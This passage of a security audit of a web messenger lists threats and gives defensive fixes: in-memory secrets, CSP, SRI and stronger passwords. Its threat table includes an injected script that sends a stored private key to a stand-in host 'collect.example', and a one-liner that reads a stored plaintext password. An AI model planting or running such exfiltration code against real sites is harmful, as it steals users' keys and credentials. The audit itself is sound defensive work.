| **XSS → password theft** | Within the 2-minute TTL window: `JSON.parse(sessionStorage.getItem('chat_pending_auth')).password` → plaintext password. | Any attacker who finds an XSS flaw |
| **Hosting provider injection** | Hostiran modifies the served HTML to include `<script>fetch('https://collect.example/steal?k='+localStorage.getItem('chat_unlocked_private_state'))</script>`. The user sees nothing unusual. The green HTTPS lock is valid. | Hosting provider staff |
| **Device forensics (localStorage)** | User's laptop is seized. Browser is not running. Investigator opens the browser's storage files on disk (SQLite databases in the browser profile directory). `localStorage` data is there in plaintext, including the full RSA private key JWK. | Law enforcement, device forensics |
| **Shared computer exposure** | User logs in on a library computer or a friend's laptop. They close the tab but don't explicitly log out. The private key sits in `localStorage` for up to 12 hours. The next person who opens DevTools has it. | Anyone with physical access to the computer |
| **Browser extension exfiltration** | A malicious or compromised browser extension (thousands exist with broad permissions) reads localStorage on every page load and sends it to a collection server. | Malicious extension authors |

### How to Fix It

#### Fix A — Remove Password from All Persistent Storage

The in-memory `pendingPasswordCache` variable is the right approach. Remove the sessionStorage write entirely:

```javascript
function savePendingPassword(email, password) {
    if (!email || !password) return;

    pendingPasswordCache = {
        email: normalizeEmail(email),
        password: String(password)
    };

    // DO NOT write to sessionStorage at all.
    // The in-memory cache is sufficient.

    if (pendingPasswordTimer) {
        window.clearTimeout(pendingPasswordTimer);
    }

    // Auto-clear after 30 seconds
    pendingPasswordTimer = window.setTimeout(() => {
        pendingPasswordCache = null;
        pendingPasswordTimer = null;
    }, 30000);
}

function takePendingPassword(email) {
    if (!pendingPasswordCache) return '';

    if (normalizeEmail(pendingPasswordCache.email) === normalizeEmail(email)
        && typeof pendingPasswordCache.password === 'string') {
        const password = pendingPasswordCache.password;
        pendingPasswordCache = null;
        if (pendingPasswordTimer) {
            window.clearTimeout(pendingPasswordTimer);
            pendingPasswordTimer = null;
        }
        return password;
    }

    return '';
}
```

#### Fix B — Remove Private Key JWK from localStorage

The 12-hour localStorage persistence is a security regression. Remove it entirely:

```javascript
function saveUnlockedPrivateJwk(email, jwk) {
    const normalizedJwk = validatePrivateJwkShape(jwk);
    if (!email || !normalizedJwk) return;

    const normalizedEmail = normalizeEmail(email);
    writeSession(PRIVATE_EMAIL_KEY, normalizedEmail);
    writeSession(PRIVATE_JWK_KEY, JSON.stringify(normalizedJwk));

    // DO NOT write to localStorage.
    // sessionStorage is cleared when the tab closes — this is a feature, not a bug.
    // Users should re-enter their password per session. This is the security tradeoff.
}
```

#### Fix C — Use Non-Extractable CryptoKey Objects Where Possible

The April 12 code already imports keys with `extractable: false` (good). Take this further by keeping CryptoKey objects in memory instead of JWK:

```javascript
// Instead of storing raw JWK in sessionStorage:
let _inMemoryPrivateKey = null;    // CryptoKey object — cannot be exported
let _inMemoryPublicKey = null;     // CryptoKey object

// When the user unlocks their key box, import into CryptoKey and discard JWK:
async function unlockAndStoreKey(privateJwk) {
    _inMemoryPrivateKey = await window.crypto.subtle.importKey(
        'jwk', privateJwk,
        { name: 'RSA-OAEP', hash: 'SHA-256' },
        false,     // NOT extractable — cannot be read back
        ['decrypt']
    );
    // privateJwk is now eligible for garbage collection
    // _inMemoryPrivateKey exists only as an opaque browser handle
}
```

The tradeoff: the user must re-enter their password when the page is refreshed or a new tab is opened. This is acceptable for a high-security messenger (Signal requires this when the app is relaunched).

#### Fix D — Add Content Security Policy and Subresource Integrity

**Server-side — add CSP header:**
```
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-{RANDOM}'; style-src 'self'; connect-src 'self'; frame-ancestors 'none'; base-uri 'self'; form-action 'self';
```

The nonce must be **randomly generated per request**, not a static value. The current static nonce (`HBVgpmPDgaZapm8aVK74BrYz`) provides no protection because an attacker can read it from any page load and reuse it.

**HTML — add SRI to the crypto.js script tag:**
```html
<script src="assets/crypto.js?v=1775923876"
    integrity="sha384-COMPUTED_HASH_HERE"
    crossorigin="anonymous"></script>
```

Generate the hash:
```bash
cat crypto.js | openssl dgst -sha384 -binary | openssl base64 -A
```

**Additional HTTP security headers:**
```
Strict-Transport-Security: max-age=63072000; includeSubDomains; preload
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
Referrer-Policy: no-referrer
Permissions-Policy: camera=(), microphone=(), geolocation=()
```

---

## Additional Finding: HTML Login Page Security Gaps

Analysis of the index.html file revealed several additional observations:

### 1. Static CSP Nonce

The page uses `nonce="HBVgpmPDgaZapm8aVK74BrYz"` on inline scripts. This nonce appears to be hardcoded, not randomly generated per request. A static nonce provides zero CSP protection — an attacker just uses the same nonce value.

**Fix:** Generate a cryptographically random nonce per HTTP response on the server side.

### 2. Form Submits Plaintext Credentials to Server

The login form (line 39) uses `method="POST"`, which submits `email` and `password` as form data directly to the server. This is the standard web login pattern, but it means the server always sees the raw password during login — reinforcing Issue #1.

**Fix:** Intercept the form submission with JavaScript. Compute the auth hash client-side. Submit the hash instead of the password.

### 3. Minimum Password Length of 6 Characters

The helper text states passwords must be at least 6 characters. This is extremely weak for a system where the password protects the encryption private key. A 6-character password has approximately 36 bits of entropy (lowercase + digits). With 210K PBKDF2 iterations, a GPU cluster can crack this in minutes.

**Fix:** Enforce a minimum of 12 characters or implement a password strength estimator (e.g., zxcvbn library).

### 4. Android APK Downloaded Over Same Domain

```html
<a href="https://afteru.ir/app.apk" class="app-download-button" download>دانلود اپلیکیشن اندروید</a>
```

The APK is served from the same Iranian-hosted domain. The hosting provider can replace the APK with a backdoored version. There is no Subresource Integrity for APK downloads. Users have no way to verify the APK's authenticity.

**Fix:** Publish the app on Google Play Store (provides signature verification). If sideloading is necessary, publish the APK hash on multiple independent platforms so users can verify.

---

## Summary and Priority

| # | Issue | Severity | Status in April 12 Code | Fix Complexity |
|---|---|---|---|---|
| 1 | Plaintext password to server | **CRITICAL** | **NOT FIXED** | Medium (client + server) |
| 2 | Private key box uploaded to server | **CRITICAL** | **NOT FIXED** | Medium (client + server) |
| 3 | Incomplete key verification | **CRITICAL** | **PARTIALLY** (fingerprint function exists, TOFU/warnings missing) | Medium (client only) |
| 4 | No forward secrecy | **CRITICAL** | **NOT FIXED** | High (protocol change) |
| 5 | No message signing | **HIGH** | **NOT FIXED** | Medium (client only) |
| 6 | Secrets in storage + no CSP/SRI | **HIGH** | **NOT FIXED** (actually regressed with localStorage) | Low–Medium |

### Recommended Implementation Order

```
Phase 1 (Immediate — breaks the decryption chain):
├── Fix #1: Client-side auth hash (server never sees password)
├── Fix #2: Store private key box locally only
└── Fix #6: Remove secrets from storage + add CSP/SRI

Phase 2 (Short-term — prevents MITM and forgery):
├── Fix #3: Complete key verification (TOFU + warnings + UI display)
└── Fix #5: Add message signing

Phase 3 (Medium-term — future-proofs the system):
└── Fix #4: Implement forward secrecy (ephemeral ECDH or Double Ratchet)
```

**Phase 1 is non-negotiable.** Without fixes #1 and #2, the system is not end-to-end encrypted in any meaningful sense. The server holds the master keys to every user's messages. All other fixes are secondary until the server can no longer decrypt private keys.

---
